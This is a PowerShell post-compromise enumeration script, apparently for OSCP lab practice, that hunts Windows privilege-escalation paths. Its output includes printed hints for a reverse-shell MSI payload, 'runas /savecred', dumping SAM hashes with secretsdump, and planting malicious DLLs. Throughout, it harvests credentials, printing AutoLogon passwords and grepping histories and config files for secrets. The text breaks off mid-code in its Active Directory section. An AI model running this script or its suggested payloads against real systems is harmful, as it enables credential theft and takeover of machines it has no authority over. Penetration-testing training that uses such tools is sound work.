#requires -Version 2.0
<#
.SYNOPSIS
    Windows Privilege Escalation Enumeration Script for OSCP Practice Labs

.DESCRIPTION
    Enumerates the most common Windows privilege escalation vectors tested
    on the OSCP exam. Designed to run on the first Windows machine where
    you already have valid credentials.

    Common OSCP Priv Esc Vectors Covered:
      - Service misconfigurations (unquoted paths, weak permissions, writable binaries)
      - Registry AlwaysInstallElevated
      - Stored credentials (cmdkey, Autologon, SAM/SYSTEM backups, Unattend files)
      - Scheduled tasks with weak permissions
      - Writable PATH directories
      - Token privileges (SeImpersonate, SeBackup, etc.)
      - Kernel exploits (missing patches)
      - DLL hijacking opportunities
      - Autorun executables with weak ACLs
      - Installed software with known CVEs
      - Network shares and mounted drives
      - Password hunting in common locations

.NOTES
    For authorized OSCP practice lab use only.
    Run from a shell as the low-privilege user you compromised.

.EXAMPLE
    powershell -ep bypass -File windows_privesc_enum.ps1
    powershell -ep bypass -File windows_privesc_enum.ps1 -OutputFile C:\temp\results.txt
#>

param(
    [string]$OutputFile = ""
)

# ── Helpers ──────────────────────────────────────────────────────────────────

$banner = @"

 ╔══════════════════════════════════════════════════════════════╗
 ║        Windows Privilege Escalation Enumerator               ║
 ║                    OSCP Practice Lab                         ║
 ╚══════════════════════════════════════════════════════════════╝

"@

function Write-Banner { Write-Host $banner -ForegroundColor Cyan }

function Write-Section {
    param([string]$Title)
    $line = "=" * 70
    Write-Host ""
    Write-Host $line -ForegroundColor Yellow
    Write-Host "  [*] $Title" -ForegroundColor Yellow
    Write-Host $line -ForegroundColor Yellow
}

function Write-Finding {
    param([string]$Message)
    Write-Host "  [!] FINDING: $Message" -ForegroundColor Red
}

function Write-Info {
    param([string]$Message)
    Write-Host "  [+] $Message" -ForegroundColor Green
}

function Write-Detail {
    param([string]$Message)
    Write-Host "      $Message" -ForegroundColor White
}

function Test-WritableFile {
    param([string]$Path)
    try {
        if (-not (Test-Path $Path)) { return $false }
        $acl = Get-Acl $Path -ErrorAction SilentlyContinue
        if (-not $acl) { return $false }
        $currentUser = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
        $userGroups = @("Everyone", "BUILTIN\Users", "Authenticated Users", $currentUser)
        foreach ($access in $acl.Access) {
            $id = $access.IdentityReference.Value
            if ($userGroups -contains $id -or $id -match "Users") {
                if ($access.FileSystemRights -match "Write|FullControl|Modify|ChangePermissions|TakeOwnership" -and
                    $access.AccessControlType -eq "Allow") {
                    return $true
                }
            }
        }
    } catch {}
    return $false
}

function Test-WritableDirectory {
    param([string]$Path)
    try {
        if (-not (Test-Path $Path)) { return $false }
        $acl = Get-Acl $Path -ErrorAction SilentlyContinue
        if (-not $acl) { return $false }
        $currentUser = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
        $userGroups = @("Everyone", "BUILTIN\Users", "Authenticated Users", $currentUser)
        foreach ($access in $acl.Access) {
            $id = $access.IdentityReference.Value
            if ($userGroups -contains $id -or $id -match "Users") {
                if ($access.FileSystemRights -match "Write|FullControl|Modify|CreateFiles" -and
                    $access.AccessControlType -eq "Allow") {
                    return $true
                }
            }
        }
    } catch {}
    return $false
}

# Start transcript if output file requested
if ($OutputFile -ne "") {
    Start-Transcript -Path $OutputFile -Force | Out-Null
}

Write-Banner

# ═══════════════════════════════════════════════════════════════════════════
# 1. SYSTEM & USER INFORMATION
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "SYSTEM INFORMATION"

Write-Info "Hostname: $env:COMPUTERNAME"
Write-Info "Current User: $env:USERNAME"
Write-Info "User Domain: $env:USERDOMAIN"

$osInfo = Get-WmiObject Win32_OperatingSystem -ErrorAction SilentlyContinue
if ($osInfo) {
    Write-Info "OS: $($osInfo.Caption) $($osInfo.Version)"
    Write-Info "Architecture: $($osInfo.OSArchitecture)"
    Write-Info "Build: $($osInfo.BuildNumber)"
    Write-Info "Service Pack: $($osInfo.ServicePackMajorVersion).$($osInfo.ServicePackMinorVersion)"
}

Write-Info "System Directory: $env:SystemRoot"
Write-Info "PowerShell Version: $($PSVersionTable.PSVersion)"

Write-Section "CURRENT USER DETAILS"

Write-Info "Whoami:"
whoami /all 2>$null | ForEach-Object { Write-Detail $_ }

Write-Section "LOCAL USERS AND GROUPS"

Write-Info "Local Users:"
Get-WmiObject Win32_UserAccount -Filter "LocalAccount=True" -ErrorAction SilentlyContinue |
    ForEach-Object { Write-Detail "$($_.Name) | Disabled=$($_.Disabled) | PasswordRequired=$($_.PasswordRequired)" }

Write-Info "Administrators Group Members:"
try {
    net localgroup Administrators 2>$null | ForEach-Object { Write-Detail $_ }
} catch {}

# ═══════════════════════════════════════════════════════════════════════════
# 2. TOKEN PRIVILEGES (SeImpersonate, etc.)
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "TOKEN PRIVILEGE CHECK"
Write-Info "Checking for dangerous token privileges..."

$privOutput = whoami /priv 2>$null
$dangerousPrivs = @(
    "SeImpersonatePrivilege",
    "SeAssignPrimaryTokenPrivilege",
    "SeBackupPrivilege",
    "SeRestorePrivilege",
    "SeDebugPrivilege",
    "SeTakeOwnershipPrivilege",
    "SeLoadDriverPrivilege",
    "SeManageVolumePrivilege"
)

foreach ($priv in $dangerousPrivs) {
    if ($privOutput -match $priv) {
        Write-Finding "$priv is ASSIGNED - potential priv esc via token abuse"
        if ($priv -eq "SeImpersonatePrivilege") {
            Write-Detail "  -> Exploit with: PrintSpoofer, GodPotato, JuicyPotato, SweetPotato, RoguePotato"
        }
        if ($priv -eq "SeBackupPrivilege") {
            Write-Detail "  -> Can read any file on the system (SAM, SYSTEM hive, etc.)"
        }
        if ($priv -eq "SeDebugPrivilege") {
            Write-Detail "  -> Can inject into SYSTEM processes or dump LSASS"
        }
        if ($priv -eq "SeLoadDriverPrivilege") {
            Write-Detail "  -> Can load a malicious kernel driver"
        }
        if ($priv -eq "SeRestorePrivilege") {
            Write-Detail "  -> Can write to any file on the system"
        }
        if ($priv -eq "SeTakeOwnershipPrivilege") {
            Write-Detail "  -> Can take ownership of any object"
        }
    }
}

# ═══════════════════════════════════════════════════════════════════════════
# 3. SERVICE MISCONFIGURATIONS
# ═══════════════════════════════════════════════════════════════════════════

# 3a. Unquoted Service Paths
Write-Section "UNQUOTED SERVICE PATHS"
Write-Info "Searching for services with unquoted paths containing spaces..."

$services = Get-WmiObject Win32_Service -ErrorAction SilentlyContinue
$unquotedFound = $false
foreach ($svc in $services) {
    $path = $svc.PathName
    if ($path -and
        $path -notmatch '^"' -and
        $path -notmatch "^'" -and
        $path -match " " -and
        $path -notmatch "^\s*$" -and
        $path -notmatch "^C:\\Windows\\system32" -and
        $path -notmatch "^C:\\Windows\\SysWOW64") {

        Write-Finding "Unquoted service path found!"
        Write-Detail "Service: $($svc.Name)"
        Write-Detail "Display: $($svc.DisplayName)"
        Write-Detail "Path:    $path"
        Write-Detail "Start:   $($svc.StartMode)"
        Write-Detail "Run As:  $($svc.StartName)"
        $unquotedFound = $true

        # Check if we can write to intermediate directories
        $pathParts = $path.Split(" ")[0..($path.Split(" ").Count - 2)]
        $currentPath = ""
        foreach ($part in $path.Split("\")) {
            if ($part -match " ") {
                $testDir = $currentPath
                if (Test-WritableDirectory $testDir) {
                    Write-Finding "  WRITABLE directory in unquoted path: $testDir"
                }
            }
            $currentPath = if ($currentPath) { "$currentPath\$part" } else { $part }
        }
    }
}
if (-not $unquotedFound) { Write-Info "No unquoted service paths found." }

# 3b. Weak Service Permissions (sc.exe / accesschk style)
Write-Section "SERVICE PERMISSION CHECKS (Writable Services)"
Write-Info "Checking for services with weak DACL permissions..."

$writableServices = $false
foreach ($svc in $services) {
    try {
        $sdResult = sc.exe sdshow $svc.Name 2>$null
        if ($sdResult) {
            $sdString = ($sdResult | Out-String)
            # Check for Everyone (WD), Authenticated Users (AU), or Users (BU) with write perms
            if ($sdString -match "\(A;[^;]*;[^;]*(?:WP|WD|DC|RP|CC|SW|RC|GA|GW)[^;]*;[^;]*;[^;]*;(?:WD|AU|BU)\)") {
                Write-Finding "Service '$($svc.Name)' may have weak permissions!"
                Write-Detail "Display: $($svc.DisplayName)"
                Write-Detail "Path:    $($svc.PathName)"
                Write-Detail "Run As:  $($svc.StartName)"
                Write-Detail "SDDL:    $sdString"
                $writableServices = $true
            }
        }
    } catch {}
}
if (-not $writableServices) { Write-Info "No obviously writable services found via SDDL check." }

# 3c. Writable Service Binaries
Write-Section "WRITABLE SERVICE BINARIES"
Write-Info "Checking if current user can overwrite service executables..."

$writableBins = $false
foreach ($svc in $services) {
    $path = $svc.PathName
    if (-not $path) { continue }
    # Extract the executable path (handle quotes and arguments)
    if ($path -match '^"([^"]+)"') {
        $exePath = $Matches[1]
    } elseif ($path -match '^(\S+)') {
        $exePath = $Matches[1]
    } else {
        continue
    }

    if ($exePath -match "^C:\\Windows\\system32" -or $exePath -match "^C:\\Windows\\SysWOW64") { continue }

    if (Test-WritableFile $exePath) {
        Write-Finding "WRITABLE service binary: $exePath"
        Write-Detail "Service: $($svc.Name) ($($svc.DisplayName))"
        Write-Detail "Run As:  $($svc.StartName)"
        Write-Detail "Start:   $($svc.StartMode)"
        $writableBins = $true
    }
}
if (-not $writableBins) { Write-Info "No writable service binaries found." }

# ═══════════════════════════════════════════════════════════════════════════
# 4. REGISTRY CHECKS
# ═══════════════════════════════════════════════════════════════════════════

# 4a. AlwaysInstallElevated
Write-Section "REGISTRY: AlwaysInstallElevated"
Write-Info "Checking if AlwaysInstallElevated is set..."

$aieHKLM = $null
$aieHKCU = $null
try {
    $aieHKLM = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction SilentlyContinue
} catch {}
try {
    $aieHKCU = Get-ItemProperty "HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer" -Name AlwaysInstallElevated -ErrorAction SilentlyContinue
} catch {}

if ($aieHKLM -and $aieHKLM.AlwaysInstallElevated -eq 1 -and
    $aieHKCU -and $aieHKCU.AlwaysInstallElevated -eq 1) {
    Write-Finding "AlwaysInstallElevated is ENABLED in both HKLM and HKCU!"
    Write-Detail "-> Generate MSI payload: msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f msi -o shell.msi"
    Write-Detail "-> Execute: msiexec /quiet /qn /i shell.msi"
} else {
    Write-Info "AlwaysInstallElevated is NOT enabled (both keys must be set to 1)."
    if ($aieHKLM) { Write-Detail "HKLM value: $($aieHKLM.AlwaysInstallElevated)" }
    if ($aieHKCU) { Write-Detail "HKCU value: $($aieHKCU.AlwaysInstallElevated)" }
}

# 4b. Autologon Credentials
Write-Section "REGISTRY: AutoLogon Credentials"
Write-Info "Checking for stored AutoLogon credentials..."

try {
    $winlogon = Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -ErrorAction SilentlyContinue
    if ($winlogon) {
        $autoUser = $winlogon.DefaultUserName
        $autoPass = $winlogon.DefaultPassword
        $autoDomain = $winlogon.DefaultDomainName
        if ($autoPass) {
            Write-Finding "AutoLogon credentials found!"
            Write-Detail "Domain:   $autoDomain"
            Write-Detail "Username: $autoUser"
            Write-Detail "Password: $autoPass"
        } elseif ($autoUser) {
            Write-Info "AutoLogon user set ($autoDomain\$autoUser) but no password stored."
        } else {
            Write-Info "No AutoLogon credentials found."
        }
    }
} catch {}

# 4c. Writable Registry Service Keys
Write-Section "REGISTRY: Writable Service Registry Keys"
Write-Info "Checking for service registry keys writable by current user..."

$writableRegSvc = $false
$serviceRegPath = "HKLM:\SYSTEM\CurrentControlSet\Services"
try {
    $serviceKeys = Get-ChildItem $serviceRegPath -ErrorAction SilentlyContinue | Select-Object -First 200
    foreach ($key in $serviceKeys) {
        try {
            $acl = Get-Acl $key.PSPath -ErrorAction SilentlyContinue
            if (-not $acl) { continue }
            $currentUser = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
            $userGroups = @("Everyone", "BUILTIN\Users", "Authenticated Users", $currentUser)
            foreach ($access in $acl.Access) {
                $id = $access.IdentityReference.Value
                if ($userGroups -contains $id -or $id -match "Users") {
                    if ($access.RegistryRights -match "WriteKey|FullControl|SetValue" -and
                        $access.AccessControlType -eq "Allow") {
                        $svcName = $key.PSChildName
                        Write-Finding "Writable service registry key: $svcName"
                        Write-Detail "Path: $($key.PSPath)"
                        Write-Detail "Identity: $id  Rights: $($access.RegistryRights)"
                        $writableRegSvc = $true
                    }
                }
            }
        } catch {}
    }
} catch {}
if (-not $writableRegSvc) { Write-Info "No writable service registry keys found." }

# ═══════════════════════════════════════════════════════════════════════════
# 5. STORED CREDENTIALS
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "STORED CREDENTIALS (cmdkey)"
Write-Info "Checking Windows Credential Manager..."

$cmdkeyOutput = cmdkey /list 2>$null | Out-String
if ($cmdkeyOutput -match "Target:") {
    Write-Finding "Stored credentials found in Credential Manager!"
    $cmdkeyOutput -split "`n" | ForEach-Object { Write-Detail $_ }
    Write-Detail "-> Try: runas /savecred /user:<domain\user> cmd.exe"
} else {
    Write-Info "No stored credentials in Credential Manager."
}

# ═══════════════════════════════════════════════════════════════════════════
# 6. SENSITIVE FILES & PASSWORD HUNTING
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "SENSITIVE FILE SEARCH"

# 6a. SAM / SYSTEM backup files
Write-Info "Checking for SAM/SYSTEM backup files..."
$samPaths = @(
    "$env:SystemRoot\repair\SAM",
    "$env:SystemRoot\repair\SYSTEM",
    "$env:SystemRoot\System32\config\RegBack\SAM",
    "$env:SystemRoot\System32\config\RegBack\SYSTEM",
    "C:\Windows\repair\SAM",
    "C:\Windows\repair\SYSTEM",
    "C:\Windows\System32\config\RegBack\SAM",
    "C:\Windows\System32\config\RegBack\SYSTEM"
)
foreach ($p in ($samPaths | Select-Object -Unique)) {
    if (Test-Path $p -ErrorAction SilentlyContinue) {
        Write-Finding "SAM/SYSTEM backup found: $p"
        Write-Detail "-> Copy both SAM and SYSTEM, then use: impacket-secretsdump -sam SAM -system SYSTEM LOCAL"
    }
}

# 6b. Unattend / Sysprep files
Write-Info "Checking for Unattend/Sysprep files with potential passwords..."
$unattendPaths = @(
    "C:\Unattend.xml",
    "C:\Windows\Panther\Unattend.xml",
    "C:\Windows\Panther\unattend.xml",
    "C:\Windows\Panther\Unattend\Unattend.xml",
    "C:\Windows\System32\Sysprep\sysprep.xml",
    "C:\Windows\System32\Sysprep\sysprep.inf",
    "C:\Windows\System32\Sysprep\unattend.xml",
    "C:\Windows\system32\sysprep.inf"
)
foreach ($p in $unattendPaths) {
    if (Test-Path $p -ErrorAction SilentlyContinue) {
        Write-Finding "Unattend/Sysprep file found: $p"
        $content = Get-Content $p -Raw -ErrorAction SilentlyContinue
        if ($content -match "(?i)(password|credentials)") {
            Write-Finding "  File appears to contain password data!"
        }
        Write-Detail "-> Review contents for embedded credentials"
    }
}

# 6c. Common password files
Write-Info "Searching for files with potential passwords..."
$passFiles = @(
    "C:\Users\*\Desktop\*.txt",
    "C:\Users\*\Documents\*.txt",
    "C:\Users\*\Desktop\*.ini",
    "C:\Users\*\Desktop\*.xml",
    "C:\Users\*\Desktop\*.cfg",
    "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
    "C:\inetpub\wwwroot\web.config",
    "C:\inetpub\wwwroot\*.config",
    "C:\xampp\passwords.txt",
    "C:\xampp\mysql\bin\my.ini",
    "C:\xampp\apache\conf\httpd.conf",
    "C:\xampp\apache\conf\extra\httpd-xampp.conf"
)
foreach ($pattern in $passFiles) {
    $files = Get-Item $pattern -ErrorAction SilentlyContinue
    foreach ($f in $files) {
        Write-Info "Found: $($f.FullName)"
        $content = Get-Content $f.FullName -Raw -ErrorAction SilentlyContinue
        if ($content -match "(?i)(password|passwd|pwd|credential|secret|api.?key)") {
            Write-Finding "  Possible password content in: $($f.FullName)"
        }
    }
}

# 6d. PowerShell history
Write-Info "Checking PowerShell history files..."
$historyPaths = @(
    "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
)
# Also check other users
$userDirs = Get-ChildItem "C:\Users" -Directory -ErrorAction SilentlyContinue
foreach ($ud in $userDirs) {
    $historyPaths += "$($ud.FullName)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
}
foreach ($hp in ($historyPaths | Select-Object -Unique)) {
    if (Test-Path $hp -ErrorAction SilentlyContinue) {
        Write-Finding "PowerShell history file found: $hp"
        $content = Get-Content $hp -ErrorAction SilentlyContinue
        $content | Where-Object { $_ -match "(?i)(password|credential|secret|runas|net user)" } |
            ForEach-Object { Write-Detail "  Interesting line: $_" }
    }
}

# ═══════════════════════════════════════════════════════════════════════════
# 7. SCHEDULED TASKS
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "SCHEDULED TASKS"
Write-Info "Checking scheduled tasks for privilege escalation opportunities..."

$tasks = schtasks /query /fo CSV /v 2>$null | ConvertFrom-Csv -ErrorAction SilentlyContinue
$taskFindings = $false
foreach ($task in $tasks) {
    $taskRunAs = $task."Run As User"
    $taskAction = $task."Task To Run"
    $taskName = $task.TaskName

    if (-not $taskAction -or $taskAction -eq "N/A") { continue }
    if ($taskRunAs -notmatch "SYSTEM|Administrator|Administrators") { continue }
    if ($taskAction -match "^COM handler$|^Custom Handler$") { continue }

    # Extract the executable path
    $exePath = $null
    if ($taskAction -match '^"([^"]+)"') {
        $exePath = $Matches[1]
    } elseif ($taskAction -match '^(\S+\.exe)') {
        $exePath = $Matches[1]
    }

    if (-not $exePath) { continue }
    if ($exePath -match "^C:\\Windows\\system32" -or $exePath -match "^C:\\Windows\\SysWOW64") { continue }

    if (Test-Path $exePath -ErrorAction SilentlyContinue) {
        if (Test-WritableFile $exePath) {
            Write-Finding "Writable scheduled task binary running as $taskRunAs!"
            Write-Detail "Task:   $taskName"
            Write-Detail "Binary: $exePath"
            Write-Detail "Run As: $taskRunAs"
            $taskFindings = $true
        }
    }

    # Check if parent directory is writable (DLL hijack potential)
    $parentDir = Split-Path $exePath -Parent -ErrorAction SilentlyContinue
    if ($parentDir -and (Test-WritableDirectory $parentDir)) {
        Write-Finding "Writable directory for scheduled task binary!"
        Write-Detail "Task:      $taskName"
        Write-Detail "Directory: $parentDir"
        Write-Detail "Binary:    $exePath"
        Write-Detail "Run As:    $taskRunAs"
        Write-Detail "-> Potential DLL sideloading opportunity"
        $taskFindings = $true
    }
}
if (-not $taskFindings) { Write-Info "No obviously exploitable scheduled tasks found." }

# ═══════════════════════════════════════════════════════════════════════════
# 8. WRITABLE PATH DIRECTORIES
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "WRITABLE PATH DIRECTORIES"
Write-Info "Checking for writable directories in system PATH..."

$pathDirs = $env:PATH -split ";"
$writablePath = $false
foreach ($dir in $pathDirs) {
    if (-not $dir -or -not (Test-Path $dir -ErrorAction SilentlyContinue)) { continue }
    if ($dir -match "^C:\\Windows\\system32" -or $dir -match "^C:\\Windows$") { continue }

    if (Test-WritableDirectory $dir) {
        Write-Finding "Writable PATH directory: $dir"
        Write-Detail "-> Place a malicious DLL or EXE here to hijack lookups"
        $writablePath = $true
    }
}
if (-not $writablePath) { Write-Info "No writable PATH directories found." }

# ═══════════════════════════════════════════════════════════════════════════
# 9. DLL HIJACKING OPPORTUNITIES
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "DLL HIJACKING CHECKS"
Write-Info "Checking for missing DLLs in writable service directories..."

$dllHijack = $false
foreach ($svc in $services) {
    $path = $svc.PathName
    if (-not $path) { continue }

    if ($path -match '^"([^"]+)"') {
        $exePath = $Matches[1]
    } elseif ($path -match '^(\S+)') {
        $exePath = $Matches[1]
    } else {
        continue
    }

    if ($exePath -match "^C:\\Windows\\system32" -or $exePath -match "^C:\\Windows\\SysWOW64") { continue }

    $parentDir = Split-Path $exePath -Parent -ErrorAction SilentlyContinue
    if ($parentDir -and (Test-Path $parentDir) -and (Test-WritableDirectory $parentDir)) {
        if ($svc.StartName -match "LocalSystem|SYSTEM") {
            Write-Finding "Service '$($svc.Name)' runs as SYSTEM from writable directory!"
            Write-Detail "Directory: $parentDir"
            Write-Detail "Binary:    $exePath"
            Write-Detail "-> Place malicious DLL in this directory for DLL sideloading"
            $dllHijack = $true
        }
    }
}
if (-not $dllHijack) { Write-Info "No obvious DLL hijacking opportunities in service directories." }

# ═══════════════════════════════════════════════════════════════════════════
# 10. AUTORUN EXECUTABLES
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "AUTORUN EXECUTABLES"
Write-Info "Checking autorun locations for writable executables..."

$autorunPaths = @()

# Registry Run keys
$runKeys = @(
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
    "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
    "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
    "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run"
)

$autorunFindings = $false
foreach ($rk in $runKeys) {
    try {
        $props = Get-ItemProperty $rk -ErrorAction SilentlyContinue
        if (-not $props) { continue }
        $props.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } | ForEach-Object {
            $val = $_.Value
            if ($val -match '^"([^"]+)"') { $exePath = $Matches[1] }
            elseif ($val -match '^(\S+\.exe)') { $exePath = $Matches[1] }
            else { return }

            if (Test-WritableFile $exePath) {
                Write-Finding "Writable autorun executable!"
                Write-Detail "Key:    $rk"
                Write-Detail "Name:   $($_.Name)"
                Write-Detail "Binary: $exePath"
                $autorunFindings = $true
            }
        }
    } catch {}
}

# Startup folders
$startupPaths = @(
    "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\Startup",
    "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"
)
foreach ($sp in $startupPaths) {
    if (Test-WritableDirectory $sp) {
        Write-Finding "Writable Startup folder: $sp"
        Write-Detail "-> Drop an executable or shortcut here"
        $autorunFindings = $true
    }
}
if (-not $autorunFindings) { Write-Info "No writable autorun executables found." }

# ═══════════════════════════════════════════════════════════════════════════
# 11. INSTALLED SOFTWARE & KNOWN VULNERABILITIES
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "INSTALLED SOFTWARE"
Write-Info "Enumerating installed software (check for known CVEs)..."

$software = @()
$regPaths = @(
    "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*",
    "HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*"
)
foreach ($rp in $regPaths) {
    $software += Get-ItemProperty $rp -ErrorAction SilentlyContinue |
        Where-Object { $_.DisplayName } |
        Select-Object DisplayName, DisplayVersion, Publisher, InstallLocation
}
$software | Sort-Object DisplayName -Unique | ForEach-Object {
    Write-Detail "$($_.DisplayName) v$($_.DisplayVersion) [$($_.Publisher)]"
    $loc = $_.InstallLocation
    if ($loc -and (Test-Path $loc -ErrorAction SilentlyContinue) -and (Test-WritableDirectory $loc)) {
        Write-Finding "  Writable install directory: $loc"
    }
}

# Flag commonly vulnerable software on OSCP
$vulnSoftware = @{
    "FileZilla"       = "Check for stored credentials in FileZilla config XML files"
    "mRemoteNG"       = "Check for confCons.xml - contains encrypted RDP/SSH credentials (easily decryptable)"
    "KeePass"         = "Check for .kdbx files, may be crackable with keepass2john"
    "PuTTY"           = "Check for stored sessions and proxy credentials in registry"
    "WinSCP"          = "Check for stored credentials in registry or WinSCP.ini"
    "VNC"             = "Check for password in registry (easily reversible)"
    "TightVNC"        = "Check for password in registry (easily reversible)"
    "RealVNC"         = "Check for password in registry (easily reversible)"
    "Jenkins"         = "Check for credentials.xml and initial admin password"
    "XAMPP"           = "Check default creds and writable htdocs"
    "Apache"          = "Check for .htpasswd files and writable webroot"
    "MySQL"           = "Check for root with no password, stored creds in my.ini"
    "Tomcat"          = "Check tomcat-users.xml for manager credentials"
}
foreach ($vs in $vulnSoftware.Keys) {
    $found = $software | Where-Object { $_.DisplayName -match $vs }
    if ($found) {
        Write-Finding "Notable software: $($found.DisplayName) v$($found.DisplayVersion)"
        Write-Detail "  -> $($vulnSoftware[$vs])"
    }
}

# ═══════════════════════════════════════════════════════════════════════════
# 12. KERNEL / PATCH LEVEL CHECKS
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "MISSING PATCHES / KERNEL EXPLOITS"
Write-Info "Checking installed hotfixes and OS version for known kernel exploits..."

Write-Info "Installed Hotfixes:"
$hotfixes = Get-HotFix -ErrorAction SilentlyContinue | Sort-Object InstalledOn -Descending -ErrorAction SilentlyContinue
$hotfixes | Select-Object -First 20 | ForEach-Object {
    Write-Detail "  $($_.HotFixID) | $($_.Description) | Installed: $($_.InstalledOn)"
}
Write-Info "Total hotfixes installed: $($hotfixes.Count)"

# Build-based kernel exploit suggestions
$buildNum = $osInfo.BuildNumber
$osCaption = $osInfo.Caption

Write-Info "Checking build $buildNum against known vulnerable versions..."

$kernelExploits = @(
    @{ Build="7600";  OS="Windows 7 / Server 2008 R2"; CVE="MS11-046"; Exploit="afd.sys local privilege escalation" },
    @{ Build="7601";  OS="Windows 7 SP1 / Server 2008 R2 SP1"; CVE="MS16-032"; Exploit="Secondary Logon Service - multiple" },
    @{ Build="9200";  OS="Windows 8 / Server 2012"; CVE="MS16-135"; Exploit="Win32k.sys elevation of privilege" },
    @{ Build="9600";  OS="Windows 8.1 / Server 2012 R2"; CVE="MS16-075"; Exploit="Hot Potato (NBNS/WPAD)" },
    @{ Build="10240"; OS="Windows 10 1507"; CVE="CVE-2019-1458"; Exploit="Win32k elevation of privilege" },
    @{ Build="10586"; OS="Windows 10 1511"; CVE="CVE-2016-7255"; Exploit="Win32k.sys elevation of privilege" },
    @{ Build="14393"; OS="Windows 10 1607 / Server 2016"; CVE="CVE-2021-1732"; Exploit="Win32k elevation of privilege" },
    @{ Build="15063"; OS="Windows 10 1703"; CVE="CVE-2018-8120"; Exploit="Win32k elevation of privilege" },
    @{ Build="16299"; OS="Windows 10 1709"; CVE="CVE-2019-0841"; Exploit="Windows AppX Deployment Service" },
    @{ Build="17134"; OS="Windows 10 1803"; CVE="CVE-2019-1253"; Exploit="Windows AppX Deployment Service" },
    @{ Build="17763"; OS="Windows 10 1809 / Server 2019"; CVE="CVE-2020-0796"; Exploit="SMBGhost (if unpatched)" },
    @{ Build="18362"; OS="Windows 10 1903"; CVE="CVE-2020-0787"; Exploit="BITS Arbitrary File Move" },
    @{ Build="18363"; OS="Windows 10 1909"; CVE="CVE-2020-0787"; Exploit="BITS Arbitrary File Move" },
    @{ Build="19041"; OS="Windows 10 2004 / Server 2004"; CVE="CVE-2021-1732"; Exploit="Win32k elevation of privilege" },
    @{ Build="19042"; OS="Windows 10 20H2"; CVE="CVE-2021-36934"; Exploit="HiveNightmare/SeriousSAM" },
    @{ Build="19043"; OS="Windows 10 21H1"; CVE="CVE-2021-36934"; Exploit="HiveNightmare/SeriousSAM" },
    @{ Build="19044"; OS="Windows 10 21H2"; CVE="CVE-2022-21882"; Exploit="Win32k elevation of privilege" },
    @{ Build="20348"; OS="Windows Server 2022"; CVE="CVE-2022-21882"; Exploit="Win32k elevation of privilege" }
)

$kernelMatch = $false
foreach ($ke in $kernelExploits) {
    if ($buildNum -eq $ke.Build) {
        Write-Finding "OS build matches known vulnerable version!"
        Write-Detail "OS:      $($ke.OS)"
        Write-Detail "CVE:     $($ke.CVE)"
        Write-Detail "Exploit: $($ke.Exploit)"
        Write-Detail "-> Verify patch status: check if specific KB is installed"
        $kernelMatch = $true
    }
}
if (-not $kernelMatch) {
    Write-Info "Build $buildNum not in quick-check list. Cross-reference with Windows Exploit Suggester."
    Write-Detail "-> Run: systeminfo > sysinfo.txt, then: windows-exploit-suggester.py --database <db> --systeminfo sysinfo.txt"
}

# ═══════════════════════════════════════════════════════════════════════════
# 13. NETWORK INFORMATION
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "NETWORK INFORMATION"

Write-Info "IP Configuration:"
ipconfig /all 2>$null | ForEach-Object { Write-Detail $_ }

Write-Info "Listening Ports:"
netstat -ano 2>$null | Select-String "LISTENING" | ForEach-Object { Write-Detail $_ }

Write-Info "ARP Table:"
arp -a 2>$null | ForEach-Object { Write-Detail $_ }

Write-Info "Routing Table:"
route print 2>$null | Select-String "\d+\.\d+\.\d+\.\d+" | ForEach-Object { Write-Detail $_ }

Write-Info "DNS Cache (recent connections):"
ipconfig /displaydns 2>$null | Select-String "Record Name" | Select-Object -First 20 | ForEach-Object { Write-Detail $_ }

Write-Info "Firewall State:"
netsh advfirewall show allprofiles state 2>$null | ForEach-Object { Write-Detail $_ }

# Internal services only accessible locally
Write-Info "Checking for internal-only services (bound to 127.0.0.1)..."
$localOnly = netstat -ano 2>$null | Select-String "127\.0\.0\.1:" | Select-String "LISTENING"
if ($localOnly) {
    Write-Finding "Services bound to localhost only (potential for port forwarding):"
    $localOnly | ForEach-Object { Write-Detail $_ }
}

# ═══════════════════════════════════════════════════════════════════════════
# 14. ACTIVE DIRECTORY QUICK CHECKS
# ═══════════════════════════════════════════════════════════════════════════

Write-Section "ACTIVE DIRECTORY QUICK ENUMERATION"

$domainJoined = (Get-WmiObject Win32_ComputerSystem -ErrorAction SilentlyContinue).PartOfDomain
Write-Info "Domain Joined: $domainJoined"

if ($domainJoined) {
    Write-Info "Domain: $env:USERDNSDOMAIN"

    Write-Info "Domain Controllers:"
    try {
        nltest /dclist:$env:USERDOMAIN 2>$null | ForEach-Object { Write-Detail $_ }
    } catch {}

    Write-Info "Domain Trusts:"
    try {
